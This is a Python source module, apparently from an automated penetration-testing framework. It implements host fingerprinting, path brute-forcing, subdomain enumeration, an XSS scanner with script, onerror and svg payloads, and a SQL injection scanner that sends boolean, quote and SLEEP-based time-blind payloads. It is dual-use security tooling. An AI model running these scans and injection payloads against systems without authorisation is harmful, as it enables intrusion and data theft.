"""Python 原生武器层（P0-1 的 Python 路线）。

为什么用 Python 重写，而不是外挂 5 个 exe
------------------------------------------
外挂二进制的真正损失不是"多几个文件"，而是**流量跑到链路外面**：
nuclei/ffuf 自己发请求 → 不进我们的台账、不进 exchanges、复测/flag 溯源都拿不到证据。
Python 内实现只多花一点性能，换来的是：共享连接池、共享台账、共享会话 cookie、
每条请求都能被 traffic_get 回放 —— 这恰好是"发现→利用→验证"闭环需要的。

所以分工是：
* **能自己做的，用 Python 做**：探活指纹、路径爆破、子域枚举、XSS 参数探测、注入判定；
* **生态无法替代的，留二进制**：nuclei 的 8000+ 模板与 DSL/flow 没有 Python 等价物，
  但它必须带 `-proxy` 走我们的记录代理（否则就是黑盒）。

本模块不依赖 `core.tools`：所有出网动作通过注入的 `fetch` 完成，
因此在单测里可以换成假 fetch，在生产里就是 `ctx.client` + 台账 + 落库的那一层。
"""

from __future__ import annotations

import asyncio
import contextlib
import hashlib
import json
import re
import time
from typing import Any, Awaitable, Callable, Iterable

Fetch = Callable[..., Awaitable[dict]]

# --------------------------------------------------------------------------- #
# 指纹库：只做客观匹配（命中哪个特征就说哪个），不做"这是什么框架所以有什么洞"
# --------------------------------------------------------------------------- #
TECH_SIGNS: tuple[tuple[str, str], ...] = (
    ("wordpress", r"wp-content|wp-includes|/wp-json/"),
    ("drupal", r"drupal\.js|sites/default/files|X-Generator:\s*Drupal"),
    ("joomla", r"/media/system/js/|com_content"),
    ("django", r"csrfmiddlewaretoken|__admin_media_prefix__"),
    ("flask", r"werkzeug|flask"),
    ("spring", r"whitelabel error page|spring-security|JSESSIONID"),
    ("express", r"connect\.sid|X-Powered-By:\s*Express"),
    ("nextjs", r"__NEXT_DATA__|/_next/static/"),
    ("nuxt", r"__NUXT__|/_nuxt/"),
    ("vue", r"data-v-[0-9a-f]{8}|vue(?:\.runtime)?(?:\.min)?\.js"),
    ("react", r"react(?:-dom)?(?:\.production)?(?:\.min)?\.js|__REACT_DEVTOOLS"),
    ("angular", r"ng-version|angular(?:\.min)?\.js"),
    ("jquery", r"jquery(?:-[\d.]+)?(?:\.min)?\.js"),
    ("bootstrap", r"bootstrap(?:\.min)?\.css"),
    ("thinkphp", r"thinkphp|X-Powered-By:\s*ThinkPHP"),
    ("laravel", r"laravel_session|XSRF-TOKEN"),
    ("php", r"X-Powered-By:\s*PHP|PHPSESSID"),
    ("aspnet", r"ASP\.NET|__VIEWSTATE|X-AspNet-Version"),
    ("tomcat", r"Apache-Coyote|JSESSIONID"),
    ("nginx", r"^nginx"),
    ("apache", r"^apache"),
    ("iis", r"^microsoft-iis"),
    ("swagger", r"swagger-ui|openapi\.json"),
    ("grafana", r"grafana"),
    ("jenkins", r"jenkins|X-Jenkins"),
    ("gitlab", r"gitlab"),
)

_DEFAULT_PORTS = (80, 443, 8080, 8443, 8000, 3000, 5000, 9000, 7001, 8888)


def _hdr(headers: dict[str, str], name: str) -> str:
    low = {str(k).lower(): str(v) for k, v in (headers or {}).items()}
    return low.get(name.lower(), "")


def detect_tech(status: int, headers: dict[str, str], body: str) -> list[str]:
    """返回命中的技术栈名（客观匹配）。"""
    blob = f"{_hdr(headers, 'server')}\n{_hdr(headers, 'x-powered-by')}\n" \
           f"{'; '.join(f'{k}: {v}' for k, v in (headers or {}).items())}\n{(body or '')[:200_000]}"
    low = blob.lower()
    out: list[str] = []
    for name, pat in TECH_SIGNS:
        if re.search(pat.lower(), low, re.I | re.M):
            out.append(name)
    return out[:8]


def favicon_hash(body: str) -> str:
    """内容哈希（用于跨站点同一套系统识别；不是 murmur3，但足够做同源判断）。"""
    return hashlib.sha256((body or "")[:4096].encode("utf-8", "ignore")).hexdigest()[:16]


async def probe_targets(fetch: Fetch, targets: Iterable[str], *, ports: str = "",
                        tech: bool = True, concurrency: int = 24,
                        per_host_timeout: float = 6.0, deadline_s: float = 60.0,
                        max_targets: int = 80) -> dict:
    """探活 + 指纹。对每个目标试 http/https，给状态码/标题/服务器/技术栈/跳转。

    `ports` 里的额外端口会先做 TCP 连接探测，再决定要不要发 HTTP。
    """
    tgts = [str(t).strip() for t in targets if str(t).strip()][:max_targets]
    extra_ports: list[int] = []
    for part in str(ports or "").replace(" ", "").split(","):
        if part.isdigit() and 0 < int(part) < 65536:
            extra_ports.append(int(part))
    sem = asyncio.Semaphore(max(1, concurrency))
    rows: list[dict[str, Any]] = []
    errors: list[str] = []

    def _urls_for(t: str) -> list[str]:
        if "://" in t:
            return [t]
        base = t.split(":")[0]
        hosts: list[str] = []
        if ":" in t:
            hosts.append(t)
        else:
            hosts.append(t)
            for p in extra_ports:
                hosts.append(f"{base}:{p}")
        urls: list[str] = []
        for h in hosts:
            urls.append(f"http://{h}")
            urls.append(f"https://{h}")
        return urls

    async def _one(t: str) -> None:
        async with sem:
            for u in _urls_for(t):
                try:
                    r = await asyncio.wait_for(
                        fetch("GET", u, follow_redirects=False, timeout_s=per_host_timeout),
                        timeout=per_host_timeout + 1)
                except Exception as exc:                        # noqa: BLE001
                    errors.append(f"{u} {type(exc).__name__}")
                    continue
                status = int(r.get("status") or 0)
                body = str(r.get("text") or "")
                headers = r.get("headers") or {}
                title = ""
                m = re.search(r"<title[^>]*>(.*?)</title>", body, re.I | re.S)
                if m:
                    title = re.sub(r"\s+", " ", m.group(1)).strip()[:100]
                rows.append({
                    "url": str(r.get("url") or u),
                    "status": status,
                    "title": title,
                    "server": _hdr(headers, "server")[:60],
                    "powered": _hdr(headers, "x-powered-by")[:40],
                    "tech": detect_tech(status, headers, body) if tech else [],
                    "len": len(body),
                    "location": _hdr(headers, "location")[:120],
                    "favicon": favicon_hash(body) if "favicon" in u else "",
                })
                # 拿到一个可用协议就不再试同主机的另一协议（省请求、少噪音）
                if status and status < 500:
                    break

    # 硬 deadline：一个工具调用不能吃掉整轮预算（实测 200 目标 × 2 协议 × 12s
    # 最坏要 5 分钟，直接把意图的 20 步预算耗光）。超时返回已拿到的部分。
    try:
        await asyncio.wait_for(asyncio.gather(*[_one(t) for t in tgts]), timeout=deadline_s)
    except asyncio.TimeoutError:
        errors.append(f"达到 {deadline_s:.0f}s 上限，已返回已完成的 {len(rows)} 条")
    rows.sort(key=lambda r: (r["status"] == 0, r["status"]))
    return {"rows": rows, "errors": errors[:40], "deadline_s": deadline_s}


# --------------------------------------------------------------------------- #
# 路径 / 参数爆破
# --------------------------------------------------------------------------- #
_MISS_WORDS = {"not found", "404", "does not exist", "cannot find", "no such",
               "不存在", "找不到", "无法找到", "页面错误", "访问的页面"}


def _is_soft_404(status: int, body: str, base_len: int) -> bool:
    """软 404：状态 200 但内容是"找不到"。用长度接近 + 关键词判断（客观启发式）。"""
    if status != 200:
        return False
    low = (body or "")[:4000].lower()
    return any(w in low for w in _MISS_WORDS) and abs(len(body) - base_len) < 64


async def brute_paths(fetch: Fetch, url_template: str, words: Iterable[str], *,
                      method: str = "GET", extensions: str = "", filter_status: str = "404",
                      concurrency: int = 24, timeout_s: float = 12.0,
                      soft404_check: bool = True) -> dict:
    """字典爆破。只回有内容差异的行，并按 (状态, 长度量级) 分组，离群先看。

    软 404 会先测一次基线（随机路径），用来识别"任何路径都 200"的站点。
    """
    if "FUZZ" not in url_template:
        return {"error": "url 里需要 FUZZ 占位（如 http://h/FUZZ）"}
    words = [str(w).strip() for w in words if str(w).strip()][:5000]
    if not words:
        return {"error": "字典为空"}
    blocked = {s.strip() for s in str(filter_status or "").split(",") if s.strip().isdigit()}
    exts = [e.strip().lstrip(".") for e in str(extensions or "").split(",") if e.strip()]
    sem = asyncio.Semaphore(max(1, concurrency))
    hits: list[dict[str, Any]] = []
    errors: list[str] = []

    base_len = 0
    if soft404_check:
        probe_url = url_template.replace("FUZZ", f"qsight-probe-{int(time.time())}")
        with contextlib.suppress(Exception):
            rb = await asyncio.wait_for(fetch(method, probe_url, timeout_s=timeout_s), timeout=timeout_s)
            base_len = len(str(rb.get("text") or ""))

    async def _one(w: str) -> None:
        async with sem:
            try:
                r = await asyncio.wait_for(fetch(method, url_template.replace("FUZZ", w),
                                          timeout_s=timeout_s), timeout=timeout_s)
            except Exception as exc:                            # noqa: BLE001
                errors.append(f"{w} {type(exc).__name__}")
                return
            status = int(r.get("status") or 0)
            if str(status) in blocked:
                return
            body = str(r.get("text") or "")
            if _is_soft_404(status, body, base_len):
                return
            hits.append({"word": w, "url": str(r.get("url") or ""), "status": status,
                         "len": len(body)})

    targets: list[str] = []
    for w in words:
        targets.append(w)
        for e in exts:
            targets.append(f"{w}.{e}")
    await asyncio.gather(*[_one(w) for w in targets[:5000]])
    return {"hits": hits, "errors": errors[:40], "words": len(targets), "baseline_len": base_len}


# --------------------------------------------------------------------------- #
# 子域枚举：多源容错 + DNS 确认 + 泛解析检测
# --------------------------------------------------------------------------- #
async def enum_subdomains(fetch: Fetch, domain: str, *, sources: bool = True,
                          wordlist: Iterable[str] | None = None,
                          timeout_s: float = 8.0, concurrency: int = 20,
                          deadline_s: float = 45.0, max_words: int = 150) -> dict:
    """被动多源 + DNS 字典兜底。返回确认解析到 IP 的主机（去泛解析）。"""
    dom = str(domain or "").strip().lower().lstrip("*.")
    if not dom or "." not in dom:
        return {"error": "需要根域名（example.com）"}
    found: dict[str, str] = {}
    notes: list[str] = []

    if sources:
        # 三个无需鉴权的公开源；任何一个失败都不影响其它（实测 crt.sh 常 502）
        endpoints = (
            f"https://crt.sh/?q=%25.{dom}&output=json",
            f"https://api.hackertarget.com/hostsearch/?q={dom}",
            f"https://rapiddns.io/subdomain/{dom}?full=1",
        )
        for url in endpoints:
            with contextlib.suppress(Exception):
                r = await asyncio.wait_for(fetch("GET", url, timeout_s=timeout_s), timeout=timeout_s)
                text = str(r.get("text") or "")
                if int(r.get("status") or 0) >= 400 or not text:
                    notes.append(f"{url.split('/')[2]} 无有效响应")
                    continue
                for m in re.finditer(rf"([a-z0-9_.-]+\.{re.escape(dom)})", text, re.I):
                    h = m.group(1).lower().strip(".")
                    if h != dom:
                        found.setdefault(h, "")
                notes.append(f"{url.split('/')[2]} -> {len(found)} 累计")

    # DNS 字典兜底（有 dnspython 就用，没有就跳过）
    dns_ok = False
    try:
        import dns.asyncresolver as _ar  # type: ignore
        import dns.resolver as _r       # type: ignore
        dns_ok = True
    except Exception:                                        # noqa: BLE001
        _ar = _r = None                                      # type: ignore

    words = [str(w).strip() for w in (wordlist or []) if str(w).strip()] or [
        "www", "mail", "api", "admin", "dev", "test", "staging", "vpn", "oa", "git",
        "jenkins", "grafana", "monitor", "db", "ftp", "sso", "portal", "app", "static",
        "cdn", "img", "m", "mobile", "internal", "intranet", "zabbix", "k8s", "docker",
    ]
    wildcard_ips: set[str] = set()
    if dns_ok:
        resolver = _r.Resolver()
        resolver.lifetime = 3.0
        with contextlib.suppress(Exception):
            ans = resolver.resolve(f"qsight-wildcard-{int(time.time())}.{dom}", "A")
            wildcard_ips = {str(x) for x in ans}

    async def _resolve(host: str) -> None:
        if not dns_ok:
            return
        try:
            ans = await asyncio.wait_for(_ar.Resolver().resolve(host, "A"), timeout=4.0)
            ips = {str(x) for x in ans}
        except Exception:                                     # noqa: BLE001
            return
        if wildcard_ips and ips and ips <= wildcard_ips:
            return                                            # 泛解析，丢弃
        found[host] = ",".join(sorted(ips))[:80]

    sem = asyncio.Semaphore(max(1, concurrency))

    async def _guarded(h: str) -> None:
        async with sem:
            await _resolve(h)

    with contextlib.suppress(asyncio.TimeoutError):
        await asyncio.wait_for(
            asyncio.gather(*[_guarded(f"{w}.{dom}") for w in words[:max_words]]),
            timeout=deadline_s)
    hosts = sorted(found, key=lambda h: (h.count("."), h))
    return {"domain": dom, "hosts": hosts, "ips": found, "notes": notes,
            "dns": dns_ok, "wildcard": bool(wildcard_ips)}


# --------------------------------------------------------------------------- #
# XSS：反射/上下文/编码绕过
# --------------------------------------------------------------------------- #
XSS_PAYLOADS = (
    "<script>alert(1)</script>",
    "'\"><svg onload=alert(1)>",
    "<img src=x onerror=alert(1)>",
    "javascript:alert(1)",
    "<details open ontoggle=alert(1)>",
)
_XSS_DOM_SINKS = re.compile(
    r"innerHTML\s*=|document\.write\s*\(|eval\s*\(|setTimeout\s*\(\s*['\"]|"
    r"location\.hash|\.html\s*\(", re.I)


def xss_context(body: str, payload: str) -> str:
    """payload 出现在哪种上下文：标签外 / 属性值 / script 里 / 已转义。

    转义判定要容忍"只转义了一半"的实现（很多站点只把 < 换成 &lt;），
    否则会把"实际可执行"的注入误报成安全。
    """
    if payload not in body:
        import html as _html
        forms = {
            _html.escape(payload, quote=True),
            payload.replace("<", "&lt;").replace(">", "&gt;"),
            payload.replace("<", "&lt;"),
        }
        return "escaped" if any(f and f in body for f in forms) else "absent"
    idx = body.find(payload)
    window = body[max(0, idx - 200): idx]
    if re.search(r"<script[^>]*>[^<]*$", window, re.I):
        return "script"
    m = re.search(r"([a-zA-Z-]+)\s*=\s*[\"'][^\"']*$", window)
    if m:
        return f"attr:{m.group(1).lower()}"
    return "html"


async def xss_scan(fetch: Fetch, url: str, param: str = "", *,
                   payloads: Iterable[str] | None = None, timeout_s: float = 12.0) -> dict:
    """参数级 XSS：反射检测 + 上下文判断 + DOM sink 线索。不给结论，只给客观现象。"""
    from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

    if "?" not in url and "FUZZ" not in url:
        return {"error": "需要带参数（或含 FUZZ）的 URL"}
    pr = urlparse(url)
    qs = parse_qs(pr.query, keep_blank_values=True)
    name = param or next(iter(qs), "q")

    def with_value(v: str) -> str:
        if "FUZZ" in url:
            return url.replace("FUZZ", v)
        q = dict(qs)
        q[name] = [v]
        return urlunparse(pr._replace(query=urlencode(q, doseq=True)))

    probes: list[dict[str, Any]] = []
    try:
        base = await fetch("GET", with_value("qsight1"), timeout_s=timeout_s)
    except Exception as exc:                                # noqa: BLE001
        return {"error": f"基线请求失败 {type(exc).__name__}: {exc}"}
    base_body = str(base.get("text") or "")

    for p in list(payloads or XSS_PAYLOADS)[:6]:
        try:
            r = await fetch("GET", with_value(p), timeout_s=timeout_s)
        except Exception as exc:                            # noqa: BLE001
            probes.append({"payload": p, "error": type(exc).__name__})
            continue
        body = str(r.get("text") or "")
        ctx = xss_context(body, p)
        probes.append({"payload": p, "status": int(r.get("status") or 0),
                       "context": ctx, "reflected": ctx not in {"absent", "escaped"},
                       "len": len(body)})
    sinks = sorted(set(_XSS_DOM_SINKS.findall(base_body)))[:6]
    return {"url": url, "param": name, "baseline_len": len(base_body),
            "probes": probes, "dom_sinks": sinks,
            "note": "context=html/script/attr 表示 payload 原样进入该上下文；"
                    "escaped 表示被转义；dom_sinks 只说明页面里有这类调用，是否可利用需自行判断。"}


# --------------------------------------------------------------------------- #
# 注入：布尔 + 时间 + 报错（有基线比对，避免误判）
# --------------------------------------------------------------------------- #
_SQL_ERR = re.compile(
    r"(sql syntax|sqlstate|unterminated|you have an error in your sql|sqlite3\.|"
    r"operationalerror|pg_query|ora-\d{4,5}|mysql_fetch|unrecognized token|"
    r"no such column|quoted string|near \".*\": syntax error)", re.I)


async def sqli_scan(fetch: Fetch, url: str, param: str = "", *, method: str = "GET",
                    body_tpl: str = "", delay_s: int = 3, timeout_s: float = 30.0) -> dict:
    """布尔差 + 时间盲注 + 报错特征。三个独立证据，全部给出原始量。"""
    from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

    if "?" not in url and not body_tpl:
        return {"error": "需要带参数的 URL（或给 body 模板）"}
    pr = urlparse(url)
    qs = parse_qs(pr.query, keep_blank_values=True)
    name = param or (next(iter(qs), "") or "id")
    base_val = (qs.get(name) or ["1"])[0] or "1"

    def build(v: str) -> tuple[str, str | None]:
        if "FUZZ" in url:
            return url.replace("FUZZ", v), None
        if body_tpl:
            if body_tpl.strip()[:1] == "{":
                with contextlib.suppress(Exception):
                    obj = json.loads(body_tpl)
                    obj[name] = v
                    return url, json.dumps(obj, ensure_ascii=False)
            return url, f"{name}={v}"
        q = dict(qs)
        q[name] = [v]
        return urlunparse(pr._replace(query=urlencode(q, doseq=True))), None

    async def call(v: str) -> dict:
        u, b = build(v)
        t0 = time.monotonic()
        r = await fetch(method.upper() if b else "GET", u, body=b, timeout_s=timeout_s)
        return {"status": int(r.get("status") or 0), "len": len(str(r.get("text") or "")),
                "ms": int((time.monotonic() - t0) * 1000),
                "err": bool(_SQL_ERR.search(str(r.get("text") or "")))}

    try:
        baseline = await call(base_val)
        true_case = await call(f"{base_val}' AND '1'='1")
        false_case = await call(f"{base_val}' AND '1'='2")
        quote_case = await call(f"{base_val}'")
        sleep_case = await call(f"{base_val}' AND SLEEP({delay_s})-- -")
    except Exception as exc:                                # noqa: BLE001
        return {"error": f"{type(exc).__name__}: {exc}"}

    bool_diff = true_case["len"] != false_case["len"] or true_case["status"] != false_case["status"]
    time_blind = (int(delay_s) >= 1 and sleep_case["ms"] >= baseline["ms"] + (int(delay_s) * 1000 * 0.6))
    return {
        "url": url, "param": name, "baseline": baseline,
        "true": true_case, "false": false_case, "quote": quote_case, "sleep": sleep_case,
        "signals": {
            "sql_error": bool(quote_case["err"]),
            "boolean_diff": bool(bool_diff),
            "time_blind": bool(time_blind),
        },
        "note": "三个信号是独立证据：报错=语法进入了解析器；布尔差=true/false 响应不同；"
                "时间差=sleep 生效。任一成立都值得继续取数据；都用 report_finding 附原始量。",
    }
